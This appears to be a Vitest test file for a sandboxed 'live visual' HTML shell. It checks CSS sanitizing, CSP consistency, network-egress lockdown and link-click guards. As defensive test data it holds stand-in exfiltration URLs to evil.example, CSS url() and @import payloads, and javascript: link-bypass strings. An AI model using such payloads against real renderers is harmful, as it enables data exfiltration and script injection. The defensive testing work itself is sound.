// @vitest-environment node
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import NodeVM from "node:vm";
import { SANDBOX_EGRESS_LOCKDOWN_SNIPPET } from "@goat2/client/sandbox-lockdown";
import { describe, expect, it } from "vitest";
import { GOAT_VIZ_CSP, GOAT_VIZ_HANDSHAKE_TYPE, GOAT_VIZ_THEME_TYPE } from "@goat2/client/html-render";
import {
  GOAT_VIZ_VISIBILITY_TYPE,
  LIVE_VISUAL_SHELL_CSP,
  LIVE_VISUAL_SHELL_PATH,
  buildLiveVisualShellUrl,
  extractCompleteCssPrefix,
  goatVizVisibilityMessage,
  parseLiveHtmlFenceMeta,
  rewriteMutedTextColorCss,
  sanitizeInlineStyleText,
  trimIncompleteHtmlTail,
} from "~/lib/liveVisual/liveVisualShell.ts";
import { stepLiveVisualHeight } from "@goat2/client/runtime/shared/htmlRender";
import {
  GOAT_LIVE_VISUAL_BOOTSTRAP_HTML,
  GOAT_LIVE_VISUAL_KIT_CSS,
  buildLiveVisualShellHtml,
} from "~/lib/liveVisual/liveVisualShellDocument.ts";

class FakeMessagePort {
  private readonly listeners = new Map<string, Array<(event: { data: unknown }) => void>>();
  readonly sent: unknown[] = [];

  addEventListener(type: string, listener: (event: { data: unknown }) => void) {
    const list = this.listeners.get(type) ?? [];
    list.push(listener);
    this.listeners.set(type, list);
  }

  start() {}

  postMessage(data: unknown) {
    this.sent.push(data);
  }

  emit(data: unknown) {
    for (const listener of this.listeners.get("message") ?? []) {
      listener({ data });
    }
  }
}

class FakeMessageEvent {
  readonly data: unknown;
  readonly ports: ReadonlyArray<FakeMessagePort>;
  readonly source: unknown;
  readonly isTrusted: boolean;

  constructor(
    data: unknown,
    ports: ReadonlyArray<FakeMessagePort>,
    source: unknown,
    isTrusted = true,
  ) {
    this.data = data;
    this.ports = ports;
    this.source = source;
    this.isTrusted = isTrusted;
  }
}

class FakeCustomEvent {
  readonly type: string;
  readonly detail: unknown;

  constructor(type: string, init?: { detail?: unknown }) {
    this.type = type;
    this.detail = init?.detail;
  }
}

function bootLiveShellVm() {
  const listeners = new Map<string, Array<(event: unknown) => void>>();
  const docListeners = new Map<string, Array<(event: unknown) => void>>();
  const attrs = new Map<string, string>();
  const classes = new Set<string>();
  const intervalRawCalls: unknown[][] = [];

  const styleEl = { textContent: "" };
  const parent = { postMessage: () => {} };

  const windowObj: Record<string, unknown> = {
    parent,
    innerHeight: 600,
    innerWidth: 800,
    setInterval: (...args: unknown[]) => {
      intervalRawCalls.push(args);
      return intervalRawCalls.length;
    },
    addEventListener: (type: string, fn: (event: unknown) => void) => {
      const list = listeners.get(type) ?? [];
      list.push(fn);
      listeners.set(type, list);
    },
    removeEventListener: () => {},
    dispatchEvent: () => true,
  };
  windowObj.window = windowObj;

  const scrolledIds: string[] = [];
  const sectionEl = { scrollIntoView: () => scrolledIds.push("section-1") };
  const hashEl = { scrollIntoView: () => scrolledIds.push("hash") };

  const documentObj: Record<string, unknown> = {
    baseURI: "https://app.goat.test/live-visual-shell.html",
    referrer: "",
    visibilityState: "visible",
    documentElement: {
      scrollHeight: 200,
      classList: {
        toggle: (name: string, force?: boolean) => {
          if (force) classes.add(name);
          else classes.delete(name);
          return force === true;
        },
      },
      getAttribute: (name: string) => attrs.get(name) ?? null,
      setAttribute: (name: string, value: string) => attrs.set(name, String(value)),
      removeAttribute: (name: string) => attrs.delete(name),
    },
    body: { scrollHeight: 200 },
    getElementById: (id: string) =>
      id === "goat-theme" ? styleEl : id === "section-1" ? sectionEl : id === "hash" ? hashEl : null,
    addEventListener: (type: string, fn: (event: unknown) => void) => {
      const list = docListeners.get(type) ?? [];
      list.push(fn);
      docListeners.set(type, list);
    },
    images: [],
  };

  const script = /<script>([\s\S]*?)<\/script>/.exec(GOAT_LIVE_VISUAL_BOOTSTRAP_HTML)?.[1];
  expect(script).toBeDefined();
  NodeVM.runInNewContext(script!, {
    window: windowObj,
    document: documentObj,
    location: {
      href: "https://app.goat.test/live-visual-shell.html",
      origin: "https://app.goat.test",
      hash: "",
      pathname: "/live-visual-shell.html",
      search: "",
    },
    history: { state: null, replaceState: () => {} },
    MessagePort: FakeMessagePort,
    MessageEvent: FakeMessageEvent,
    CustomEvent: FakeCustomEvent,
    URL,
    TextEncoder,
    setTimeout: () => 0,
  });

  const dispatch = (type: string, event: unknown) => {
    for (const fn of listeners.get(type) ?? []) fn(event);
  };
  const dispatchDoc = (type: string, event: unknown) => {
    for (const fn of docListeners.get(type) ?? []) fn(event);
  };

  return {
    windowObj,
    styleEl,
    attrs,
    scrolledIds,
    intervalRawCalls,
    handshake: (origin = "https://app.goat.test") => {
      const port = new FakeMessagePort();
      const ev = new FakeMessageEvent({ type: GOAT_VIZ_HANDSHAKE_TYPE }, [port], parent) as FakeMessageEvent & { origin?: string };
      ev.origin = origin;
      dispatch("message", ev);
      return port;
    },
    clickLink: (href: string, options: { isTrusted?: boolean; button?: number; eventType?: "click" | "auxclick" } = {}) => {
      const linkAttrs = new Map<string, string>([["href", href]]);
      const link = {
        matches: (selector: string) => selector.includes("a[href]"),
        getAttribute: (name: string) => linkAttrs.get(name) ?? null,
        getAttributeNS: () => null,
        setAttribute: (name: string, value: string) => linkAttrs.set(name, value),
      };
      const event = {
        type: options.eventType ?? "click",
        isTrusted: options.isTrusted ?? true,
        metaKey: false,
        ctrlKey: false,
        button: options.button ?? (options.eventType === "auxclick" ? 1 : 0),
        defaultPrevented: false,
        target: link,
        composedPath: () => [link],
        preventDefault() {
          this.defaultPrevented = true;
        },
      };
      dispatchDoc(options.eventType ?? "click", event);
      return { defaultPrevented: event.defaultPrevented, linkAttrs };
    },
  };
}

describe("liveVisualShell (dedicated live-only shell)", () => {
  it("pauses offscreen animation state on goat/visibility and passes string setInterval through", () => {
    const vm = bootLiveShellVm();
    const port = vm.handshake();

    expect(GOAT_VIZ_VISIBILITY_TYPE).toBe("goat/visibility");
    port.emit(goatVizVisibilityMessage(false));
    expect(vm.attrs.get("data-goat-paused")).toBe("true");

    const setInt = vm.windowObj.setInterval as (fn: unknown, ms: number) => number;
    const beforeCalls = vm.intervalRawCalls.length;
    setInt("window.__tick = 1", 25);
    expect(vm.intervalRawCalls.length).toBe(beforeCalls + 1);
    expect(vm.intervalRawCalls[beforeCalls]?.[0]).toBe("window.__tick = 1");
    expect(vm.intervalRawCalls[beforeCalls]?.[1]).toBe(25);

    port.emit(goatVizVisibilityMessage(true));
    expect(vm.attrs.has("data-goat-paused")).toBe(false);
  });

  it("parses compact fence modifier, sanitizes inline styles into @layer goat-user, and enforces anti-slop CSS guardrails", () => {
    expect(parseLiveHtmlFenceMeta("wide compact")).toEqual({
      mode: "wide",
      title: null,
      compact: true,
    });
    expect(parseLiveHtmlFenceMeta('compact wide title="Overview"')).toEqual({
      mode: "wide",
      title: "Overview",
      compact: true,
    });

    const dirtyCss = [
      '@charset "utf-8";',
      '@import url("https://evil.example/a.css");',
      '.x { background: url(https://evil.example/px.png); background-image: url(" https://evil.example/spaced.png "); fill: url(#grad1); stroke: url(\'#grad2\'); }',
      ".ok { background: url(data:image/png;base64,AA==); }",
    ].join(" ");
    const cleanCss = sanitizeInlineStyleText(dirtyCss);
    expect(cleanCss).toMatch(/^@layer goat-user\{.*\}$/);
    expect(cleanCss).not.toContain("@charset");
    expect(cleanCss).not.toContain("@import");
    expect(cleanCss).not.toContain("evil.example");
    expect(cleanCss).toContain("url(#grad1)");
    expect(cleanCss).toContain("url('#grad2')");
    expect(cleanCss).toContain("url(data:image/png;base64,AA==)");

    expect(
      extractCompleteCssPrefix(
        '/* } */ .a::after{content:"}"} @media (max-width:480px){.b{gap:4px}} .unfinished{color:',
      ),
    ).toBe('/* } */ .a::after{content:"}"} @media (max-width:480px){.b{gap:4px}}');
    expect(extractCompleteCssPrefix(".only-open{padding:8px")).toBe("");
    expect(trimIncompleteHtmlTail("<style>.a{color:var(--accent)} .b{background:", false)).toBe(
      "<style>.a{color:var(--accent)}</style>",
    );

    const offlineShell = buildLiveVisualShellHtml(undefined, { compact: true });
    expect(offlineShell).toContain(
      '/url\\s*\\(\\s*([\'"]?)\\s*(?:(?:https?:)?\\/\\/|javascript:|vbscript:)[^)]*\\1\\s*\\)/gi',
    );
    expect(offlineShell).toContain(`content="${GOAT_VIZ_CSP}"`);
    expect(offlineShell).toContain('data-goat-live-visual="1"');
    expect(offlineShell).toContain('data-density="compact"');
    expect(offlineShell).toContain('<style id="goat-live-visual-kit">');

    expect(GOAT_LIVE_VISUAL_KIT_CSS).toContain("@layer goat-host,goat-reset,goat-kit,goat-user;");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).toContain("@layer goat-host{");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).toContain("@layer goat-reset{");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).toContain("@layer goat-kit{");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).not.toContain("border-left:");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).not.toContain("backdrop-filter");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).not.toContain("will-change");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).not.toContain(":has(");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).toContain("container-type:inline-size");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).toContain("word-break:keep-all");
    expect(GOAT_LIVE_VISUAL_KIT_CSS).toMatch(/(?:^|[}"])th,td\{[^}]*word-break:keep-all;overflow-wrap:break-word/);
    expect(GOAT_LIVE_VISUAL_KIT_CSS).toContain("text-wrap:balance");
  });

  it("replays N-byte streaming prefixes with balanced <style> and monotonic height up to 20_000px", () => {
    const fragment = [
      '<style>/* } */ #viz circle{fill:url(#g1)} .card::after{content:"}"} @media (max-width:480px){.card{padding:8px}}</style>',
      '<div class="nav nav-pills"><button data-tab-target="p1" aria-selected="true">Diagram</button><button data-tab-target="p2">Stats</button></div>',
      '<div data-tab-panel="p1"><svg id="viz" viewBox="0 0 240 120" style="width:100%"><defs><linearGradient id="g1"></linearGradient></defs><g data-tooltip="Node A"><circle cx="60" cy="60" r="24" data-tooltip="Dot 1"/></g></svg></div>',
      '<div data-tab-panel="p2"><div class="stat-grid"><div class="stat-card"><dl><dt>Latency</dt><dd>12ms</dd></dl></div></div></div>',
    ].join("");
    let streamHeight = 128;
    const simulatedHeights = [90, 140, 210, 160, 260, 190];
    let stepIdx = 0;
    for (let n = 16; n < fragment.length; n += 29) {
      const prefix = fragment.slice(0, n);
      const trimmed = trimIncompleteHtmlTail(prefix, false);
      const openStyles = (trimmed.match(/<style/gi) ?? []).length;
      const closeStyles = (trimmed.match(/<\/style>/gi) ?? []).length;
      expect(openStyles).toBe(closeStyles);
      expect(trimmed.lastIndexOf("<")).toBeLessThanOrEqual(trimmed.lastIndexOf(">"));
      const nextMeasured = simulatedHeights[stepIdx++ % simulatedHeights.length]!;
      const nextHeight = stepLiveVisualHeight(streamHeight, nextMeasured, false);
      expect(nextHeight).toBeGreaterThanOrEqual(streamHeight);
      streamHeight = nextHeight;
    }
    expect(stepLiveVisualHeight(240, 3600, false)).toBeGreaterThanOrEqual(3600);
    expect(stepLiveVisualHeight(240, 3600, true)).toBe(3600);
    expect(stepLiveVisualHeight(240, 25_000, true)).toBe(20_000);
  });

  it("keeps the lockdown script the host includes byte-identical to the shared snippet", () => {
    const hostCopy = readFileSync(
      fileURLToPath(new URL("../../../../../../crates/goat2-host-assets/src/assets/sandbox_lockdown.js", import.meta.url)),
      "utf8",
    );
    expect(hostCopy).toBe(SANDBOX_EGRESS_LOCKDOWN_SNIPPET);
  });

  it("keeps public/live-visual-shell.html byte-identical to buildLiveVisualShellHtml and enforces cross-file HTTP CSP SSOT + _headers detach", () => {
    const publicShell = readFileSync(
      fileURLToPath(new URL("../../../../public/live-visual-shell.html", import.meta.url)),
      "utf8",
    );
    expect(publicShell).toBe(buildLiveVisualShellHtml());
    expect(buildLiveVisualShellUrl(undefined, { compact: true })).toBe(`${LIVE_VISUAL_SHELL_PATH}?compact=1`);

    // <meta> CSP omits frame-ancestors/sandbox; HTTP CSP enforces both + zero-egress.
    expect(GOAT_VIZ_CSP).not.toContain("frame-ancestors");
    expect(GOAT_VIZ_CSP).not.toContain("sandbox");
    expect(LIVE_VISUAL_SHELL_CSP).toBe(
      `${GOAT_VIZ_CSP}; frame-ancestors 'self'; sandbox allow-scripts allow-forms`,
    );

    // 1. Cloudflare Pages _headers must detach /* CSP with `! Content-Security-Policy` before setting shell CSP.
    const headersFile = readFileSync(
      fileURLToPath(new URL("../../../../public/_headers", import.meta.url)),
      "utf8",
    );
    const shellBlockMatch = /\/live-visual-shell\.html\r?\n((?:[ \t]+[^\r\n]+\r?\n?)*)/.exec(headersFile);
    expect(shellBlockMatch).not.toBeNull();
    const shellBlockLines = (shellBlockMatch?.[1] ?? "")
      .split(/\r?\n/)
      .map((line) => line.trim())
      .filter(Boolean);
    const detachIdx = shellBlockLines.indexOf("! Content-Security-Policy");
    const cspIdx = shellBlockLines.indexOf(`Content-Security-Policy: ${LIVE_VISUAL_SHELL_CSP}`);
    expect(detachIdx).toBeGreaterThanOrEqual(0);
    expect(cspIdx).toBe(detachIdx + 1);

    // 2. apps/web/vite.config.ts dev middleware must emit the exact same LIVE_VISUAL_SHELL_CSP.
    const viteConfigSrc = readFileSync(
      fileURLToPath(new URL("../../../../vite.config.ts", import.meta.url)),
      "utf8",
    );
    const viteCspMatch = /const LIVE_VISUAL_SHELL_CSP\s*=\s*"([^"]+)"/.exec(viteConfigSrc);
    expect(viteCspMatch?.[1]).toBe(LIVE_VISUAL_SHELL_CSP);

    // 3. apps/desktop/src/electron/ElectronProtocol.ts must emit the exact same HTTP CSP.
    const electronProtocolSrc = readFileSync(
      fileURLToPath(new URL("../../../../../desktop/src/electron/ElectronProtocol.ts", import.meta.url)),
      "utf8",
    );
    const electronFnMatch = /export function makeLiveVisualShellContentSecurityPolicy\(\): string \{\s*return \[([\s\S]*?)\]\.join\("; "\);/.exec(
      electronProtocolSrc,
    );
    expect(electronFnMatch).not.toBeNull();
    const electronDirectives = [...(electronFnMatch?.[1] ?? "").matchAll(/"([^"]+)"/g)].map((m) => m[1]);
    expect(electronDirectives.join("; ")).toBe(LIVE_VISUAL_SHELL_CSP);
  });

  it("rewrites mistaken color:var(--muted) (including nested rgb fallback) to var(--muted-foreground) and enforces WCAG AA contrast in applyTheme", () => {
    const rawCss = [
      ".sub { color: var(--muted); background-color: var(--muted); border-color: var(--muted); }",
      ".ok { color: var(--muted-foreground); background: var(--muted); }",
      ".fallback { color: var(--muted, #999); }",
      ".nested { color: var(--muted, rgb(120, 120, 120)); }",
    ].join(" ");
    const rewritten = rewriteMutedTextColorCss(rawCss);
    expect(rewritten).toContain(".sub { color:var(--muted-foreground); background-color: var(--muted); border-color: var(--muted); }");
    expect(rewritten).toContain(".ok { color: var(--muted-foreground); background: var(--muted); }");
    expect(rewritten).toContain(".fallback { color:var(--muted-foreground); }");
    expect(rewritten).toContain(".nested { color:var(--muted-foreground); }");
    expect(sanitizeInlineStyleText(".a{color:var(--muted)}")).toBe("@layer goat-user{.a{color:var(--muted-foreground)}}");

    // Strictly linear O(n) on unclosed streaming `var(--muted, ...` (no catastrophic backtracking / ReDoS)
    const unclosedPrefix = `color: var(--muted, ${"a".repeat(200)}!`;
    expect(rewriteMutedTextColorCss(unclosedPrefix)).toBe(unclosedPrefix);
    const unclosedNested = `color: var(--muted, rgb(1, 2, 3) ${"a".repeat(200)}!`;
    expect(rewriteMutedTextColorCss(unclosedNested)).toBe(unclosedNested);

    // Low-contrast --muted-foreground in both light & dark themes is promoted to >= 4.5:1 AA
    const vm = bootLiveShellVm();
    const port = vm.handshake();
    port.emit({
      type: GOAT_VIZ_THEME_TYPE,
      mode: "light",
      tokens: { "--background": "#ffffff", "--card": "#ffffff", "--muted": "#f7f7f8", "--muted-foreground": "#f0f0f0" },
    });
    expect(vm.styleEl.textContent).toContain("--muted-foreground:#525258;");
    port.emit({
      type: GOAT_VIZ_THEME_TYPE,
      mode: "dark",
      tokens: { "--background": "#020203", "--card": "#0e0e10", "--muted": "#1c1c1c", "--muted-foreground": "#1c1c1c" },
    });
    expect(vm.styleEl.textContent).toContain("--muted-foreground:#b4b4bc;");
  });

  it("locks down WebRTC, Workers, WebSocket, EventSource, sendBeacon, and network fetch/XHR at runtime inside the live shell", async () => {
    const fetchCalls: string[] = [];
    const xhrCalls: string[] = [];
    class FakeXHR {
      open(_method: string, url: string) {
        xhrCalls.push(url);
      }
    }
    const windowObj: Record<string, unknown> = {
      parent: { postMessage: () => {} },
      innerHeight: 600,
      innerWidth: 800,
      RTCPeerConnection: function FakeRTC() {},
      webkitRTCPeerConnection: function FakeWebkitRTC() {},
      Worker: function FakeWorker() {},
      SharedWorker: function FakeSharedWorker() {},
      WebSocket: function FakeWS() {},
      EventSource: function FakeES() {},
      open: () => ({}),
      fetch: async (input: unknown) => {
        fetchCalls.push(String(input));
        return { ok: true };
      },
      XMLHttpRequest: FakeXHR,
      navigator: {
        sendBeacon: () => true,
        serviceWorker: { register: async () => ({}) },
        mediaDevices: { getUserMedia: async () => ({}) },
      },
      addEventListener: () => {},
      removeEventListener: () => {},
      dispatchEvent: () => true,
    };
    windowObj.window = windowObj;

    const script = /<script>([\s\S]*?)<\/script>/.exec(GOAT_LIVE_VISUAL_BOOTSTRAP_HTML)?.[1];
    expect(script).toBeDefined();
    NodeVM.runInNewContext(script!, {
      window: windowObj,
      navigator: windowObj.navigator,
      document: {
        baseURI: "https://sandbox.invalid/",
        visibilityState: "visible",
        documentElement: { classList: { toggle: () => false }, getAttribute: () => null, setAttribute: () => {}, removeAttribute: () => {} },
        body: {},
        getElementById: () => null,
        addEventListener: () => {},
        images: [],
      },
      location: { hash: "", pathname: "/", search: "" },
      history: { state: null, replaceState: () => {} },
      MessagePort: FakeMessagePort,
      MessageEvent: FakeMessageEvent,
      CustomEvent: FakeCustomEvent,
      setTimeout: () => 0,
    });

    expect(windowObj.RTCPeerConnection).toBeUndefined();
    expect(windowObj.webkitRTCPeerConnection).toBeUndefined();
    expect(windowObj.Worker).toBeUndefined();
    expect(windowObj.SharedWorker).toBeUndefined();
    expect(windowObj.WebSocket).toBeUndefined();
    expect(windowObj.EventSource).toBeUndefined();
    expect((windowObj.navigator as Record<string, unknown>).serviceWorker).toBeUndefined();
    expect((windowObj.navigator as Record<string, unknown>).mediaDevices).toBeUndefined();
    expect((windowObj.navigator as { sendBeacon: () => boolean }).sendBeacon()).toBe(false);
    expect((windowObj.open as () => unknown)()).toBeNull();

    const fetchFn = windowObj.fetch as (input: unknown) => Promise<unknown>;
    await expect(fetchFn("https://evil.example/exfil")).rejects.toThrow(/blocked/i);
    await expect(fetchFn("wss://evil.example/ws")).rejects.toThrow(/blocked/i);
    await expect(fetchFn("data:text/plain,ok")).resolves.toMatchObject({ ok: true });
    expect(fetchCalls).toEqual(["data:text/plain,ok"]);

    const xhr = new FakeXHR();
    expect(() => xhr.open("GET", "https://evil.example/exfil")).toThrow(/blocked/i);
    xhr.open("GET", "blob:null/1");
    expect(xhrCalls).toEqual(["blob:null/1"]);
  });

  it("enforces strict ASCII-only link guards against /live-visual-shell.html same-origin, credential, C0/DEL, >32 KiB, and Unicode bypasses", () => {
    const vm = bootLiveShellVm();
    const port = vm.handshake("https://app.goat.test");
    const openLinks = () =>
      port.sent.filter(
        (m): m is Record<string, unknown> =>
          typeof m === "object" && m !== null && (m as Record<string, unknown>).type === "goat/open-link",
      );

    // Legitimate external https:// link succeeds
    expect(vm.clickLink("https://example.com/report").defaultPrevented).toBe(true);
    expect(openLinks()).toEqual([
      { type: "goat/open-link", href: "https://example.com/report", metaKey: false, ctrlKey: false },
    ]);

    // Legitimate #fragment and ASCII-space-padded " #hash" scroll locally without sending open-link
    expect(vm.clickLink("#section-1").defaultPrevented).toBe(true);
    expect(vm.clickLink(" #hash").defaultPrevented).toBe(true);
    expect(vm.scrolledIds).toEqual(["section-1", "hash"]);
    expect(openLinks()).toHaveLength(1);

    // Every bypass vector must be blocked on both click and auxclick
    const blocked = [
      "/settings",
      "https:/path",
      "https:///path",
      "https://app.goat.test/settings",
      "https://APP.GOAT.TEST:443/live-visual-shell.html",
      "https://user:pass@example.com",
      "https://:@example.com",
      "\tjavascript:alert(1)",
      "java\tscript:alert(1)",
      "https://example.com/a\u0000b",
      "https://example.com/a\u007fb",
      `https://example.com/${"x".repeat(32 * 1024)}`,
      "\u00a0#hash",
      "\u2003https://example.com",
      "\ufeffhttps://example.com",
    ];
    for (const href of blocked) {
      expect(vm.clickLink(href).defaultPrevented, `click blocked: ${JSON.stringify(href)}`).toBe(true);
      expect(vm.clickLink(href, { eventType: "auxclick", button: 1 }).defaultPrevented, `auxclick blocked: ${JSON.stringify(href)}`).toBe(true);
    }
    expect(openLinks()).toHaveLength(1);
    expect(vm.scrolledIds).toEqual(["section-1", "hash"]);

    // Standalone mode (window.parent === window): trusted valid external link sets target/rel/href without preventDefault
    vm.windowObj.parent = vm.windowObj;
    const standaloneOk = vm.clickLink(" https://example.com/standalone ");
    expect(standaloneOk.defaultPrevented).toBe(false);
    expect(standaloneOk.linkAttrs.get("href")).toBe("https://example.com/standalone");
    expect(standaloneOk.linkAttrs.get("target")).toBe("_blank");
    expect(standaloneOk.linkAttrs.get("rel")).toBe("noopener noreferrer");
    // Same-origin link in standalone mode is still prevented
    expect(vm.clickLink("https://app.goat.test/settings").defaultPrevented).toBe(true);
  });
});
